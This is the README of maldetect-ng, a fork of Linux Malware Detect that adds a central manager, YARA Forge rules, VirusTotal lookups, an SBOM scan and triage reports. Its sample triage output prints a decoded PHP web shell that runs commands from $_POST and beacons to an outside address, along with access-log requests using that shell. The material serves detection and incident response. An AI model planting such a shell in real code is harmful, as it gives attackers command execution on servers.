<!--
Linux Malware Detect v2.0.1
            (C) 2002-2026, R-fx Networks <proj@rfxn.com>
            (C) 2026, Ryan MacDonald <ryan@rfxn.com>
            (C) 2026, w3llr00t3d
This program may be freely redistributed under the terms of the GNU GPL v2

--- Fork Modification Notice ---
Modified by w3llr00t3d, 2026:
Forked as maldetect-ng; added 3 levels of yara forge rules support,
report hit grouping by signature and file hash, VirusTotal hash lookups,
SBOM vulnerability and full scans when malware is found,
a centralized manager with maldet-agent, triage context, sibling sweep,
deobfuscation preview and web shell timeline for hits, and a
false-positive allowlist synced from the manager
See CHANGELOG or Git history for detailed commit logs.
-->

# maldetect-ng

<p align="center">
  <picture>
    <source media="(prefers-color-scheme: dark)" srcset="assets/banner-dark.svg">
    <source media="(prefers-color-scheme: light)" srcset="assets/banner-light.svg">
    <img alt="Linux Malware Detect" src="assets/banner-dark.svg" width="830">
  </picture>
</p>

<p align="center">
  <a href="CHANGELOG"><img src="https://img.shields.io/badge/version-2.0.1--ng.15-blue.svg?style=flat-square" alt="Version"></a>
  <a href="COPYING.GPL"><img src="https://img.shields.io/badge/license-GPL_v2-green.svg?style=flat-square" alt="License: GPL v2"></a>
  <a href="#install"><img src="https://img.shields.io/badge/platform-Linux-orange.svg?style=flat-square" alt="Platform: Linux"></a>
</p>

**maldetect-ng** is a fork of [Linux Malware Detect (LMD)](https://github.com/rfxn/linux-malware-detect)
v2.0.1. It keeps everything upstream LMD does and adds an optional central manager with
agents, YARA Forge rule packages, report grouping by signature and hash, VirusTotal hash
lookups, an SBOM vulnerability scan when malware is found, an automatic full scan on
hit, triage context for every hit (file context, sibling sweep, deobfuscation preview,
web shell timeline from the access logs),
and a false-positive workflow whose allowlist syncs to every agent.

This page covers only what maldetect-ng adds. For everything else (installation, scanning,
monitoring, quarantine, alerting, hooks, signatures), see the full documentation in
[README](README) or `man maldet`.

> (C) 2002-2026, R-fx Networks &lt;proj@rfxn.com&gt;<br>
> (C) 2026, Ryan MacDonald &lt;ryan@rfxn.com&gt;<br>
> (C) 2026, w3llr00t3d<br>
> Licensed under [GNU GPL v2](COPYING.GPL)

---

## Contents

- [Install](#install)
- [1. Central Manager and Agent](#1-central-manager-and-agent)
- [2. YARA Forge Rule Packages](#2-yara-forge-rule-packages)
- [3. Report Grouping by Signature and Hash](#3-report-grouping-by-signature-and-hash)
- [4. VirusTotal Hash Lookup (optional)](#4-virustotal-hash-lookup-optional)
- [5. SBOM Vulnerability Scan on Hit (optional)](#5-sbom-vulnerability-scan-on-hit-optional)
- [6. Full Scan on Hit (optional)](#6-full-scan-on-hit-optional)
- [7. Triage Context on Hit](#7-triage-context-on-hit)
- [8. False Positives and the Allowlist](#8-false-positives-and-the-allowlist)
- [9. New Command-Line Options](#9-new-command-line-options)
- [10. Settings Summary](#10-settings-summary)
- [License and Support](#license-and-support)

All new settings live in `/usr/local/maldetect/conf.maldet` and, except
`syft_command` / `grype_command` and `triage_timeline_log_paths`, can also be set per run
with `-co`. Every feature
except report grouping and triage context is off by default, so a fresh install scans
and quarantines like upstream LMD. Triage context only reads files and adds a section to
reports of scans that found something; turn it off with the `triage_*` settings.

---

## Install

```bash
./install.sh              # same as upstream LMD
./install.sh --with-sbom  # also install syft and grype for the SBOM scan
./install.sh --help
```

`--with-sbom` is opt-in. It installs [syft](https://github.com/anchore/syft) and
[grype](https://github.com/anchore/grype) with Anchore's official installers (GitHub
release, checksum verified) and downloads the grype vulnerability database (about
100 MB). Tools already on `PATH` are left alone, and a failed download never fails the
LMD install.

| Environment variable | Purpose | Default |
|----------------------|---------|---------|
| `SBOM_BIN_DIR` | Where syft and grype are installed (keep it on `PATH`) | `/usr/local/bin` |
| `SYFT_VERSION` | Pin a syft release, e.g. `v1.57.2` | latest |
| `GRYPE_VERSION` | Pin a grype release | latest |

```bash
SBOM_BIN_DIR=/opt/bin SYFT_VERSION=v1.57.2 ./install.sh --with-sbom
```

The central manager and its agents have their own installers, covered in the next section.

---

## 1. Central Manager and Agent

An optional Docker-based web manager collects status and scan results from every maldet
host. Each host runs `maldet-agent`, which enrolls with a token (OSSEC-style), pins the
manager's agent CA, and then checks in every 15 minutes over mutual TLS with its
maldet and signature versions, YARA and YARA Forge settings, and new scan reports.

```bash
# On the manager host (needs Docker with compose)
sudo manager/install.sh --domain manager.example.com --email you@example.com

# On each maldet host
sudo agent/install.sh --manager manager.example.com:8443 --token mdng_... --ca-pin <sha256>
```

The manager's first-start admin password is printed by the installer and in
`docker compose logs manager`. The dashboard shows the most recent hosts with hits,
every server with hits and agents that haven't checked in for 48 hours.

![Manager dashboard: totals, hits per day and the most recent hosts with hits](assets/screenshots/manager-dashboard.png)

From the manager you can quarantine or restore a single file, a selection or a whole
scan, start scans and signature updates on a host, and mark a hit as a false positive
so every agent stops reporting it (see section 8).

![Agent page: host and maldet status, recent hits with quarantine and restore, actions, and scans](assets/screenshots/manager-agent.png)

You can also review, diff, edit and roll back conf.maldet. Every change is shown as a
diff before it is sent to the host.

![Reviewing a conf.maldet change before sending it to a host](assets/screenshots/manager-config.png)

Sign-in can use Keycloak (OpenID Connect with PKCE) with role mapping, and `--fips` runs
the manager and its TLS proxy on the RHEL 9 OpenSSL FIPS provider. The System page shows
the sign-in settings, the FIPS status of the running process and the certificates in use.

![System page: OpenID Connect sign-in, FIPS 140-3 status, web certificate and agent CA](assets/screenshots/manager-system.png)

Full documentation: [manager/README.md](manager/README.md).

---

## 2. YARA Forge Rule Packages

maldetect-ng downloads and maintains the [YARA Forge](https://yarahq.github.io/)
community rule packages from the [YARA Forge GitHub releases](https://github.com/YARAHQ/yara-forge/releases).
Pick one of three tiers. Each tier includes the rules of the one before it.

| Tier | What it is | YARA rules added |
|------|------------|------------------|
| `core` | High accuracy, low false positives (default) | 5,078 |
| `extended` | More coverage, a few more false positives | 10,848 |
| `full` | Every rule; needs YARA 4.3+ or YARA-X | 11,853 |

Rule counts are from YARA Forge release `20261122` and change with each release. They are
added on top of LMD's own signatures (about 3,700 YARA rules in `rfxn.yara`).

How an update works:

1. The release zip is downloaded and checked against the SHA-256 digest GitHub publishes.
2. The rules are test-compiled with the local `yara` or `yr` engine.
3. Only then do they replace `sigs/yara-forge/yara-forge.yar`, and they are precompiled
   when `yarac` (or `yr compile`) is available.

A failed download or a rule set that does not compile leaves the current rules in place.
Forge rules use YARA modules ClamAV cannot evaluate, so they always run on native YARA.
With `scan_yara=auto`, turning Forge on enables native YARA whenever a yara/yr binary
exists, even alongside ClamAV (which keeps handling `rfxn.yara` per `scan_yara_scope`).

**Requires:** `yara` or `yr` (YARA-X), and `unzip` or `python3` to unpack releases.

| Setting | Purpose | Default |
|---------|---------|---------|
| `scan_yara_forge` | Enable YARA Forge rules: `0` / `1` | `0` |
| `scan_yara_forge_tier` | `core`, `extended` or `full` | `core` |
| `scan_yara_forge_update` | Fetch the latest release on each signature update (`-u` and the update crons) | `1` |
| `scan_yara_forge_release` | `latest`, or a release tag such as `20261122` to pin | `latest` |
| `scan_yara_forge_url` | Mirror URL for the package zip (skips the GitHub lookup and digest check; rules are still test-compiled) | empty |

```bash
# Turn on the core tier and fetch it now
maldet -co scan_yara_forge=1 --update-yara-forge

# Switch to the extended tier and force a re-download
maldet -co scan_yara_forge=1,scan_yara_forge_tier=extended --update-yara-forge --force
```

Hits are reported with the `{YARA}` prefix, like other native YARA hits.

---

## 3. Report Grouping by Signature and Hash

Text scan reports list hits grouped by detection signature instead of one flat
`FILE HIT LIST`. Each signature shows how many files it matched, then each file hash
with its VirusTotal results (when lookups are on) and the numbered file paths. If one
signature matched files with different contents, each hash gets its own block.

The same scan of four files, in stock LMD and in maldetect-ng:

**Before: stock LMD 2.0.1**

![Stock LMD report: a flat FILE HIT LIST, one line per file](assets/screenshots/report-before-stock.png)

**After: maldetect-ng**

![maldetect-ng report: hits grouped by signature with hash, VirusTotal results and numbered files](assets/screenshots/report-after-ng.png)

HTML reports add the same view after the hit cards. JSON reports add
`reports[].groups.by_signature[]` and `reports[].groups.by_hash[]`.

| Setting | Purpose | Default |
|---------|---------|---------|
| `report_group_hits` | `1` grouped by signature, `0` classic flat list | `1` |

Stored legacy `session.*` files always keep the classic layout, because quarantine,
clean and external tools parse them.

---

## 4. VirusTotal Hash Lookup (optional)

With `vt_lookup=1` and a [VirusTotal API key](https://www.virustotal.com/gui/my-apikey),
each unique hit hash is looked up with the VirusTotal v3 API when a scan finishes, before
alerts go out. **Only the hash is sent; files are never uploaded.** Reports then show the
detection ratio, the suggested threat label, verdicts from notable engines and a link to
the VirusTotal report (text, HTML and JSON).

![VirusTotal results for a signature group in the text report](assets/screenshots/virustotal.png)

Requests are spaced `vt_request_interval` seconds apart (20 by default, under the public
API limit of 4 per minute), so a scan with many unique hashes takes longer to finish.
Hashes beyond `vt_max_lookups` are marked "not checked". Results are cached in
`sess/vt.cache` and stored per scan in `sess/vt.SCANID`. The API key is passed to curl
through a private temp file, never on the command line.

| Setting | Purpose | Default |
|---------|---------|---------|
| `vt_lookup` | Look up hit hashes after each scan: `0` / `1` | `0` |
| `vt_api_key` | VirusTotal API key (required) | empty |
| `vt_request_interval` | Seconds between requests | `20` |
| `vt_max_lookups` | Maximum requests per scan (`0` = no limit) | `30` |
| `vt_cache_hours` | Hours a cached result is reused | `24` |
| `vt_notable_engines` | Engines listed first in verdicts | `Kaspersky,Microsoft,ESET-NOD32,BitDefender,Sophos,Symantec,ClamAV,Google` |
| `vt_max_engines` | Engine verdicts shown per hash | `5` |

```bash
# Add VirusTotal results to an existing report (works without vt_lookup=1)
maldet --vt-lookup latest
maldet --vt-lookup 050910-1534.21135
maldet -e latest
```

---

## 5. SBOM Vulnerability Scan on Hit (optional)

Malware often gets in through a vulnerable package. With `sbom_scan_on_hit=1`, a scan
that finds malware also runs `syft_command | grype_command` before alerts go out:
syft writes an SBOM of the OS packages under `/`, and grype scans it. The default
`grype_command` uses the template `internals/alert/sbom.grype.kev.tpl`, which lists only
vulnerabilities in the CISA Known Exploited Vulnerabilities (KEV) catalog, fixed and
not fixed.

![SBOM scan section of a report listing CISA KEV vulnerabilities in installed packages](assets/screenshots/sbom-kev.png)

The output goes into text and HTML reports, e-mail alerts and JSON reports
(`reports[].sbom`), and is stored per scan in `sess/sbom.SCANID`. A missing tool, a
failure (the pipe runs with `pipefail`) or a timeout is noted in the report and never
fails the scan.

**Requires:** syft and grype on `PATH` (`./install.sh --with-sbom` installs them).

| Setting | Purpose | Default |
|---------|---------|---------|
| `sbom_scan_on_hit` | Run the SBOM scan when a scan finds malware: `0` / `1` | `0` |
| `syft_command` | SBOM generator, writes the SBOM to stdout | `syft scan dir:/ -o syft-json --quiet --select-catalogers os` |
| `grype_command` | Vulnerability scanner, reads the SBOM on stdin | `grype --quiet -o template -t .../alert/sbom.grype.kev.tpl` (KEV only) |
| `sbom_timeout` | Maximum seconds for the SBOM scan (`0` = no limit) | `1800` |
| `sbom_max_lines` | Maximum report lines kept from grype output (`0` = no limit) | `200` |

Because they run as root, `syft_command` and `grype_command` can only be set in
`conf.maldet`, not with `-co` or `import_config_url`. To report every vulnerability
instead of KEV only:

```bash
grype_command="grype --quiet -o table"              # all vulnerabilities
grype_command="grype --quiet -o table --only-fixed" # only ones with a fix
```

---

## 6. Full Scan on Hit (optional)

With `full_scan_on_hit=1`, a scan that finds malware outside `/` starts a follow-up scan
of all of `/` in a new maldet process, with its own scan ID and report. Its alert subject
starts with `Full Scan - `.

- It inherits the first scan's `-co`, `-x`, `-i` and `-qd` options.
- It reuses the first scan's SBOM results instead of running syft and grype again.
- No loops: hook scans, scans that already covered `/`, and the follow-up itself never
  start another one.

| Setting | Purpose | Default |
|---------|---------|---------|
| `full_scan_on_hit` | Follow-up scan of `/` after a scan with hits: `0` / `1` | `0` |

```bash
# Scan web roots; if anything is found, check the whole host and its packages
maldet -co full_scan_on_hit=1,sbom_scan_on_hit=1 -a /home/?/public_html
```

---

## 7. Triage Context on Hit

Every scan that finds something adds a **TRIAGE CONTEXT** section to its report (text,
HTML, JSON and alerts) with what helps work out how each file got there. Nothing in the
file is run. Settings: `triage_*` in conf.maldet.

- **File context**: owner and group (with uid/gid), mode, size, inode and link count, and
  the modify, change, access and birth times. Processes that hold the file open, are
  running it or have it mapped (from `/proc`, or `lsof` where there is no `/proc`) are
  listed with their user and command line. This is captured when the hit is found,
  before quarantine moves the file.
- **Who changed it**: auditd records for the file (`ausearch`), the syscall, login user
  (auid), user, pid, command and executable. They exist only if an audit watch covered
  the path, for example `auditctl -w /home -p wa -k maldet`; the report says how to add
  one when there are none. Events that the maldet monitor (inotify) logged for the file
  are listed too.
- **Sibling sweep**: other files in the same tree (by default the hit's parent directory
  and one level up, 4 levels deep) that were modified within 120 seconds of the hit, or
  that belong to the hit's owner when that owner owns 20% or less of the files there,
  such as a web server user dropping files into a site. Dropped malware usually comes in
  batches. These are leads to review, not detections. Files with the same hash are left
  out on purpose: a scan already reports each of them as a hit.
- **Deobfuscation preview**: base64, gzinflate / gzuncompress / gzdecode, str_rot13,
  strrev, hex2bin, URL decoding, `atob`, `unescape`, `String.fromCharCode`, `chr()`
  chains and `\x` escapes in PHP and JavaScript are decoded layer by layer, and the
  innermost layer is shown with indicators such as `eval`, `system`, `$_POST`, URLs and
  IP addresses. The decoders are reimplemented in `internals/lmd_deobf.py`; the file is
  never evaluated. Needs python3 (or `/usr/libexec/platform-python`).
- **Web shell timeline**: the access logs that could have served the file are found and
  the requests for its URL are listed: the first request, each source address (with the
  client from `X-Forwarded-For` when a proxy is in front) with its request count, first
  and last time, methods, status codes and user agent, and the logged-in user where the
  log records one (Atlassian `X-AUSERNAME`). Suspicious requests on the same site within
  an hour of the file's mtime or ctime are listed too: POST/PUT, upload and plugin
  endpoints, exploit strings and scripts requested from upload directories. That second
  list is what catches a malicious plugin JAR, a backdoored `node_modules` package or a
  shell reached through `index.php`, whose own path never appears in a log. Logs are only
  read, by `internals/lmd_timeline.py`; needs python3.

Where the timeline gets its logs, in this order:

| Layer | What is read |
|-------|--------------|
| Web server configs | Apache (`CustomLog`, `LogFormat`, vhost `DocumentRoot`, `Alias`, `ProxyPass`, `Include`), nginx (`access_log`, `log_format`, `root`, `alias`, `proxy_pass`, `include`), OpenLiteSpeed/LiteSpeed vhost configs |
| Tomcat and Atlassian | `server.xml` `AccessLogValve` (directory, prefix, suffix and its `pattern`, so Atlassian's custom format parses), `appBase` webapps and `Context` paths, Jira/Confluence/Bitbucket home access logs; instances found from running JVMs (`-Dcatalina.base`) and `/opt/atlassian` |
| Hosting panels | cPanel domlogs per domain, Plesk `vhosts/system/*/logs`, DirectAdmin `/var/log/httpd/domains`, CyberPanel `/home/*/logs` |
| Running processes | log files web servers and JVMs hold open; Node.js processes' open log files, PM2 logs and their systemd journal (morgan, pino, bunyan, winston formats detected); a front proxy is matched to Tomcat, Node.js or a container by the port it proxies to and merged in |
| Containers | the hit's host path is mapped into its Docker or containerd/Kubernetes container (overlay layers, bind mounts, volumes); its json-file or CRI stdout logs, the web server configs inside it (through `/proc/<pid>/root`) and ingress controller logs are read |
| Override | `triage_timeline_log_paths`: globs, or `DOCROOT=GLOB` pairs |

Rotated and compressed copies (`.1`, `-YYYYMMDD`, `.gz`, `.bz2`, `.xz`) are read too. When
nothing can be tied to a file the report says so and why. Logs kept only off the host
(Loki, ELK, a CDN) cannot be read, and logs already rotated away are gone.

```
TRIAGE CONTEXT:

/home/bob/public_html/wp-content/uploads/up.php
  State:       on disk
  Owner:       www-data:www-data (uid 33, gid 33)
  File:        mode 644, 229 bytes, inode 688795, 1 link(s)
  Modified:    2026-11-29 10:15:02 +0000
  Changed:     2026-11-29 10:15:02 +0000 (inode change: owner, mode or rename)
  Processes:   none had the file open when it was detected
  Audit log:   11/29/2026 10:15:02 openat by auid=unset uid=www-data pid=4242 comm=php-fpm8.2 exe=/usr/sbin/php-fpm8.2
  Siblings:    1841 files checked under /home/bob/public_html/wp-content; 1 modified within 120s of the hit; 2 owned by www-data (2 of 1841 files here)
               [mtime,owner] 2026-11-29 10:15:03 +0000 www-data 37 bytes /home/bob/public_html/wp-content/uploads/x.php
  Deobfuscated: 1 encoded layer(s) decoded (nothing was executed)
               1. eval(gzinflate(base64_decode('...'))) (120 -> 99 bytes)
               Indicators: system, $_POST, url http://203.0.113.9/gate.php, ip 203.0.113.9
               Decoded preview:
               | <?php
               | if (isset($_POST['c'])) { system($_POST['c']); }
               | $beacon = 'http://203.0.113.9/gate.php';
  Timeline:    3 request(s) for this file (/wp-content/uploads/up.php)
               Log source: nginx server shop.test (/etc/nginx/nginx.conf) [docroot] 2 file(s)
               First request: 2026-11-29 10:15:22 +0000 203.0.113.9 POST /wp-content/uploads/up.php 200 "python-requests/2.31"
               Addresses:   203.0.113.9: 2 request(s), 2026-11-29 10:15:22 +0000 to 2026-11-29 10:16:40 +0000, POST:2, status 200:2, "python-requests/2.31"
                            198.51.100.4 (via 10.0.0.2): 1 request(s), 2026-11-29 10:15:42 +0000, GET:1, status 200:1, "curl/8.4"
               Requests:
               | 2026-11-29 10:15:22 +0000 203.0.113.9 POST /wp-content/uploads/up.php 200 "python-requests/2.31"
               | 2026-11-29 10:15:42 +0000 198.51.100.4 (via 10.0.0.2) GET /wp-content/uploads/up.php?c=id 200 "curl/8.4"
               | 2026-11-29 10:16:40 +0000 203.0.113.9 POST /wp-content/uploads/up.php 200 "python-requests/2.31"
               Suspicious requests within 3600s of the file's mtime/ctime:
               | 2026-11-29 10:14:52 +0000 203.0.113.9 POST /wp-admin/async-upload.php 200 "python-requests/2.31" [POST,upload/plugin endpoint]
```

The manager shows the same context on each scan page. `maldet --triage SCANID` (or
`latest`) collects it again for an existing report.

| Setting | Purpose | Default |
|---------|---------|---------|
| `triage_file_context` | File context, open processes, auditd and inotify records: `0` / `1` | `1` |
| `triage_audit_timeout` | Seconds per audit log search (3 timeouts skip the rest) | `10` |
| `triage_sibling_sweep` | Sibling sweep: `0` / `1` | `1` |
| `triage_sibling_levels` | Directories above the hit's directory where the tree starts | `1` |
| `triage_sibling_depth` | How deep the tree is listed | `4` |
| `triage_sibling_window` | mtime window in seconds | `120` |
| `triage_sibling_max` | Most siblings listed per hit | `20` |
| `triage_sibling_max_files` | Most files examined per tree | `50000` |
| `triage_sibling_timeout` | Seconds to list one tree | `30` |
| `triage_deobfuscate` | Deobfuscation preview: `0` / `1` | `1` |
| `triage_deobf_max_bytes` | Bytes of each file examined | `1048576` |
| `triage_deobf_max_lines` | Decoded lines shown per file | `15` |
| `triage_max_files` | Most hit files triaged per scan, `0` = no limit | `50` |
| `triage_timeline` | Web shell timeline: `0` / `1` | `1` |
| `triage_timeline_log_paths` | Extra log globs or `DOCROOT=GLOB` pairs (conf.maldet only) | empty |
| `triage_timeline_window` | Seconds either side of the file's mtime/ctime searched for suspicious requests | `3600` |
| `triage_timeline_max_requests` | Requests listed per file (first and last kept) | `15` |
| `triage_timeline_max_mb` | MB read per log file (the newest part of a larger one) | `256` |
| `triage_timeline_total_mb` | MB read per scan in all | `2048` |
| `triage_timeline_rotated` | Rotated copies read per log | `10` |
| `triage_timeline_timeout` | Seconds for the whole timeline | `120` |
| `triage_timeline_journal` | Search the systemd journal of Node.js units: `0` / `1` | `1` |

---

## 8. False Positives and the Allowlist

In the manager, **False positive** on a hit (agent page or scan page, operator role or
higher) marks it and adds an allowlist entry that every agent applies to maldet:

| Allowlist by | Goes to on each host | Effect |
|--------------|----------------------|--------|
| The file's hash (recommended) | `ignore_hashes` | Only that exact content is ignored, anywhere |
| The signature | `ignore_sigs` | No file is reported for that signature |
| The path, or its directory | `ignore_paths` | That file or directory is no longer scanned |
| Only mark this hit | nothing | The hit is marked; maldet keeps reporting the file |

Marking by hash, signature or path also marks every matching hit already reported by
any agent, and hits in later reports are marked when they arrive. Marked hits are not
counted as open on the dashboard. The **Allowlist** page lists the entries with who
added them and why, lets you add or remove entries by hand, and shows which agents have
applied the current list. Removing an entry makes its hits detections again.

Agents (0.3.0 and later) fetch the list on their next poll, within about a minute, check
its checksum, and write it into a managed block of `ignore_hashes`, `ignore_sigs` and
`ignore_paths`; entries you add to those files yourself are kept. Set
`allow_remote_allowlist=0` in agent.conf to refuse it on a host.

`ignore_hashes` is new in maldetect-ng and also works without the manager: one MD5,
SHA-1 or SHA-256 per line; any hit whose file has a listed hash is dropped before it is
recorded or quarantined.

---

## 9. New Command-Line Options

| Option | Purpose |
|--------|---------|
| `--update-yara-forge [--force]` | Download or update the configured YARA Forge tier; `--force` re-downloads even if current |
| `--vt-lookup [SCANID\|latest]` | Add VirusTotal hash results to an existing scan report |
| `--triage [SCANID\|latest]` | Collect triage context again for an existing scan report |
| `install.sh --with-sbom` | Also install syft and grype |
| `install.sh --help` | Show installer options |
| `manager/install.sh` | Install the central manager (see section 1) |
| `maldet-agent enroll\|checkin\|status` | Enroll and run the agent (see section 1) |

---

## 10. Settings Summary

```bash
# YARA Forge
scan_yara_forge="0"
scan_yara_forge_tier="core"        # core | extended | full
scan_yara_forge_update="1"
scan_yara_forge_release="latest"
scan_yara_forge_url=""

# Reports and VirusTotal
report_group_hits="1"
vt_lookup="0"
vt_api_key=""
vt_request_interval="20"
vt_max_lookups="30"
vt_cache_hours="24"
vt_notable_engines="Kaspersky,Microsoft,ESET-NOD32,BitDefender,Sophos,Symantec,ClamAV,Google"
vt_max_engines="5"

# SBOM scan and full scan on hit
sbom_scan_on_hit="0"
syft_command="syft scan dir:/ -o syft-json --quiet --select-catalogers os"
grype_command="grype --quiet -o template -t ${libpath:-/usr/local/maldetect/internals}/alert/sbom.grype.kev.tpl"
sbom_timeout="1800"
sbom_max_lines="200"
full_scan_on_hit="0"

# Triage context on hit
triage_file_context="1"
triage_audit_timeout="10"
triage_sibling_sweep="1"
triage_sibling_levels="1"
triage_sibling_depth="4"
triage_sibling_window="120"
triage_sibling_max="20"
triage_sibling_max_files="50000"
triage_sibling_timeout="30"
triage_deobfuscate="1"
triage_deobf_max_bytes="1048576"
triage_deobf_max_lines="15"
triage_max_files="50"
triage_timeline="1"
triage_timeline_log_paths=""
triage_timeline_window="3600"
triage_timeline_max_requests="15"
triage_timeline_max_mb="256"
triage_timeline_total_mb="2048"
triage_timeline_rotated="10"
triage_timeline_timeout="120"
triage_timeline_journal="1"
```

See [CHANGELOG](CHANGELOG) (entries `v2.0.1-ng.N`) for the history of each feature.

---

## License and Support

maldetect-ng is a derivative work of Linux Malware Detect, distributed under the
[GNU GPL v2](COPYING.GPL) like upstream. Upstream LMD is (C) 2002-2026 R-fx Networks
and (C) 2026 Ryan MacDonald; the fork's additions are (C) 2026 w3llr00t3d.

maldetect-ng is not supported by R-fx Networks. Report problems with the features on
this page to the fork's maintainer, not to upstream. For upstream LMD, see
https://github.com/rfxn/linux-malware-detect.
